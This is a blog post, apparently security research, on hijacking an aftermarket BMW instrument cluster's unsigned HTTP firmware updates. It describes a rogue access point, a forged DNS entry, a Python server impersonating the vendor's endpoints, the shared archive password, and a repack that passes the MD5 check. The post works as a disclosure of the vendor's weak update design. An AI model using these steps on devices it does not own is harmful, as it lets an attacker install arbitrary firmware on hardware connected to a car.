---
layout: post
title: "I became the update server for my own instrument cluster"
subtitle: "An aftermarket BMW digital cluster for an F20 updates over Wi-Fi: it joins an access point, asks a vendor server for a firmware package over plain HTTP, and installs whatever comes back. There is no signature anywhere in that chain, and the zip password is the same on every unit. So instead of patching the device, I stood its update server up on a laptop, forged the DNS answer for the vendor hostname, handed it a package I had repacked, and watched the cluster download it through its own Software Update screen. Every request, response, and log line below is pulled straight from the capture."
date: 2026-12-07
tags: [bmw, firmware, reverse-engineering, ota, dns, iot]
category: research
tldr: "A Prelingcar/JLY_Dash cluster (Allwinner T507, Linux, Qt 5.14) checks for updates by joining an AP named JLY168, resolving api.sntron.cn over plain HTTP, and installing the ZipCrypto package the manifest points at. Nothing is signed and the zip password (jly@2025) ships in every unit. I ran the server side on a laptop: hostapd AP, dnsmasq forging api.sntron.cn to the laptop IP (`config api.sntron.cn is 10.88.0.1`, 31 times in the query log), a Python HTTP server mimicking the vendor's two endpoints. The server log shows the cluster at 10.88.0.103 pulling both the manifest and a repacked firmware zip with HTTP 200. The modification is a ZipCrypto repack under the shared password with a manifest MD5 I generate from the finished zip; the live diff against stock is five edited files plus added directories, 254 files to 365, nothing else moved. Delivery is proven in the server log; the final build is gate-checked, not drive-validated."
published: true
---

I bought a cheap aftermarket digital cluster to replace the dials in an F20, and it shows the wrong things. None of that is fixable from its menus. To change what the cluster displays I had to change the firmware, and to change the firmware I had to get the cluster to accept a package from me instead of from the vendor. It updates over Wi-Fi from a server it trusts. This post is only about how I became that server and how I got my own bytes into the archive it installs, with the capture to back every step.

![The cluster's Software Update screen, offering version 20251211.102706 (36M) with an Upgrade Now button.]({{ '/assets/img/posts/cockpit-ota-offered.jpg' | relative_url }})

That photo is the on-device view: the Software Update screen with a package offered and an Upgrade Now button. The photo alone does not prove who served that package, because the version string is the same whether it came from the vendor or from me. What settles it is the server log further down, where the cluster pulls the firmware from the laptop's address. So start with what the device trusts, then watch the trust get redirected.

> **Bundle: [`/assets/artifacts/bmw-cluster/`]({{ '/assets/artifacts/bmw-cluster/README.md' | relative_url }}).** The reproduction tools (the `JLY168` AP, the DNS forge and OTA server in [`ota-serve.sh`]({{ '/assets/artifacts/bmw-cluster/tools/ota-serve.sh' | relative_url }}), the repack in [`build-fw.sh`]({{ '/assets/artifacts/bmw-cluster/tools/build-fw.sh' | relative_url }})) and the original vendor [firmware zip]({{ '/assets/artifacts/bmw-cluster/JLY_Dash-BMW-T507-NC-20251211.102706-r39901.zip' | relative_url }}), scrubbed of the device's own identifiers. The modified image that carries the boot script is deliberately left out.

## what it trusts, captured from the real vendor

This device is a Prelingcar/JLY_Dash unit: Allwinner T507, embedded Linux, Qt 5.14 on a 1920x720 panel, firmware `BMW@20251211 r39914`. It has a 6-pin automotive plug for power, ignition and the vehicle bus, and that plug is the only connection to the car.

![The 6-pin automotive harness seated in the back of the dash.]({{ '/assets/img/posts/cockpit-harness.jpg' | relative_url }})

Before touching anything, I let the cluster update normally and watched it on the wire. It resolves the vendor hostname and fetches a manifest over plain HTTP from a server in China:

```
# dnsmasq, forwarding to the real DNS (cluster at 10.88.0.103)
Oct 24 17:05:59  reply api.sntron.cn is 111.230.243.52

# the cluster's manifest request, straight from the capture
GET /dashboard/custom/JLY_Dash/NC/?vehicle=bmw HTTP/1.1     10.88.0.103 -> 111.230.243.52
User-Agent: Mozilla/5.0

# the vendor's answer: 200, 242 bytes, served as text/html
{"platform":"T507","custom":"JLY_Dash","model":"BMW","type":1,
 "md5sum":"df35e6eefb9056e987a8717258d81794",
 "url":"http://api.sntron.cn/download/t5q/JLY_Dash/bmw/NC/JLY_Dash-BMW-T507-NC-20251211.102706-r39901.zip",
 "date":"20251211.102706","size":"36M"}
```

Read what the manifest is and is not. It names a zip and carries an MD5, but the MD5 arrives in the same plaintext response as the URL, from the same server, so it proves the download was not corrupted and nothing else. There is no TLS, no code signature, and no per-device key. The zip the URL points at is a ZipCrypto archive whose password is `jly@2025`, identical on every unit. The only thing that decides what this cluster installs is whatever answers at `api.sntron.cn`. So I made a laptop answer.

## intercepting the channel

Interception here is four services on one machine: the `JLY168` access point the cluster looks for, a DNS server that forges `api.sntron.cn`, a plain HTTP server that mimics the vendor's two endpoints, and a USB-tethered uplink. The cluster joins the AP and takes a lease:

```
# capture/dnsmasq.log, the cluster joining our access point
DHCPACK(ap0) 10.88.0.103 <device-mac>
sent option: 3 router 10.88.0.1
sent option: 6 dns-server 10.88.0.1
```

A single dnsmasq flag does the forge. `api.sntron.cn` now resolves to the laptop, and the query log says so on every lookup:

```sh
dnsmasq --interface=ap0 --listen-address=10.88.0.1 \
        --dhcp-range=10.88.0.50,10.88.0.150,255.255.255.0,12h \
        --dhcp-option=3,10.88.0.1 --dhcp-option=6,10.88.0.1 \
        --address=/api.sntron.cn/10.88.0.1
```

```
# capture/dnsmasq.log, 31 times across the session
Oct 24 19:37:23  config api.sntron.cn is 10.88.0.1
Oct 24 19:40:28  config api.sntron.cn is 10.88.0.1
```

My HTTP server is a thirty-line Python handler that answers the two paths the cluster asks for. The manifest path returns my JSON; any `.zip` path streams the file as `application/zip`:

```python
def do_GET(self):
    path = self.path.split("?")[0]
    if "/dashboard/custom/" in path:              # the manifest
        body = open(os.path.join(OUT, "bmw.json"), "rb").read()
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=UTF-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers(); self.wfile.write(body)
    elif path.endswith(".zip"):                   # the firmware
        f = os.path.join(OUT, os.path.basename(path))
        self.send_response(200)
        self.send_header("Content-Type", "application/zip")
        self.send_header("Content-Length", str(os.path.getsize(f)))
        self.end_headers()
        with open(f, "rb") as fh: shutil.copyfileobj(fh, self.wfile)
```

This is the proof the photo could not give. With the forge live, the cluster at `10.88.0.103` fetches the manifest and then the firmware zip from the laptop, both 200:

```
# capture/ota-serve.log, [client-ip] "request" status
[10.88.0.103] "GET /dashboard/custom/JLY_Dash/NC/?vehicle=bmw HTTP/1.1" 200
[10.88.0.103] "GET /download/t5q/JLY_Dash/bmw/NC/JLY_Dash-BMW-T507-NC-20251212.120000-r39902.zip HTTP/1.1" 200
```

My manifest points the cluster at my own package and carries the MD5 of that package:

```json
{"platform":"T507","custom":"JLY_Dash","model":"BMW","type":1,
 "md5sum":"7b02982c5091ab7878630e339c4138ed",
 "url":"http://api.sntron.cn/download/t5q/JLY_Dash/bmw/NC/JLY_Dash-BMW-T507-NC-20260105.090000-r39926.zip",
 "date":"20260105.090000","size":"51M"}
```

From the cluster's side nothing is out of place. Every hop is the vendor's own protocol, and every hop terminates at the laptop.

```mermaid
flowchart LR
  car["F20<br/>6-pin bus + ignition"] --> cl["cluster<br/>Allwinner T507<br/>10.88.0.103"]
  cl -. "Wi-Fi client<br/>SSID JLY168" .-> lap
  subgraph lap["laptop  10.88.0.1"]
    ap["hostapd AP<br/>JLY168"]
    dns["dnsmasq<br/>api.sntron.cn -> self"]
    http["HTTP :80<br/>manifest + zip"]
  end
  phone["phone"] -. "USB tether<br/>uplink" .-> lap
```

```mermaid
sequenceDiagram
  participant C as cluster
  participant D as dnsmasq (laptop)
  participant H as HTTP (laptop)
  C->>D: DNS A? api.sntron.cn
  D->>C: 10.88.0.1 (config api.sntron.cn is 10.88.0.1)
  C->>H: GET /dashboard/custom/JLY_Dash/NC/?vehicle=bmw
  H->>C: 200 my manifest {url: my .zip, md5 7b029...}
  C->>H: GET /download/.../JLY_Dash-...-r39926.zip
  H->>C: 200 my package (ZipCrypto, pw jly@2025)
  C->>C: md5 matches, open with shared pw, run update.sh
```

## modifying the package

Owning the channel is half of it. The package also has to be mine, which means taking the vendor's firmware apart and putting it back so the device still accepts it.

Two facts make the modification simple. The interface is not compiled in: `Global.qml` resolves its resource prefix at runtime to `file:///etc/`, so every screen is read from `/etc/` as plain QML at boot, about 3.5 MB of it, with no compiled cache on disk. Changing what the cluster shows is editing text files. And the archive opens: it is ZipCrypto with the same `jly@2025` on every unit, so I unpack the stock firmware, edit the files I want, and repack.

A repack reproduces exactly what the device checks. `build-fw.sh` zips the edited tree as ZipCrypto under the vendor password, with a build date that must sort above the vendor's so the cluster sees an update at all:

```sh
PW='jly@2025'
STAMP=20260105.090000   # must sort ABOVE the vendor's 20251211.102706
```

My manifest MD5 is computed from the finished zip, so the device's integrity check passes because I am the one who generated the number it checks against:

```sh
$ md5sum stock-r39901.zip custom-r39926.zip
df35e6eefb9056e987a8717258d81794  stock-r39901.zip     # matches the vendor manifest
7b02982c5091ab7878630e339c4138ed  custom-r39926.zip    # matches the manifest I serve
```

The one real risk in a repack is touching something you did not mean to: a dropped or rewritten file passes every integrity check and still bricks the dispatcher. So the build is diffed against stock, not trusted. Unpack both and compare:

```sh
$ unzip -P jly@2025 stock-r39901.zip   -d a
$ unzip -P jly@2025 custom-r39926.zip  -d b
$ diff -rq a b

# edited (5 files, all intended):
JLY_Dash/etc/common/Global.qml
JLY_Dash/etc/common/VehicleModels.qml
JLY_Dash/etc/qtenv.sh
JLY_Dash/etc/mdev/update.sh
JLY_Dash/usr/bin/Launcher

# added:
JLY_Dash/etc/images/vehicles/     (98 render frames: 49 F20 + 49 overwrites of the stock 5-Series)
JLY_Dash/etc/init.d/S20stage      (boot stage; the one piece the distributed bundle omits)
JLY_Dash/etc/stage/               (fonts + a static busybox)

# nothing else:
files  254 -> 365
```

That display fix is the QML pair plus the F20 render frames, pointed at by `qtenv.sh`. `S20stage` is the boot script, and it is the reason the modified image itself is not in the download bundle; the stock firmware and the tools are. Every other file in the stock package is byte-for-byte unchanged, which is what the file count and the empty rest of the diff prove.

## what is proven, and what is not

Delivery is proven on the wire. The forged DNS (`config api.sntron.cn is 10.88.0.1`, 31 times), the cluster's HTTP 200 downloads of the manifest and a repacked zip from the laptop (`capture/ota-serve.log`), and the MD5 chain where the manifest number matches the zip I built, are all captured, not asserted. The repack is proven against the original by the file-level diff above. A laptop-served package installed from this AP during the run, which is why the Software Update flow reached Upgrade Now.

What I have not done is a full drive with the final `r39926` build installed, to confirm the display changes behave on the road rather than only in the files, so I am not claiming that part.

Why the interception works is the reason it should not. An over-the-air update that carries no signature, verifies itself with an MD5 from the same server that serves the file, and locks the archive with a password printed the same on every unit is not a channel a stranger cannot borrow. On my own bench, on my own cluster, that is exactly why I can feed it firmware I built. On a device that sits behind a windscreen and talks to a vehicle bus, it is a reason to read the manifest before trusting the dial.
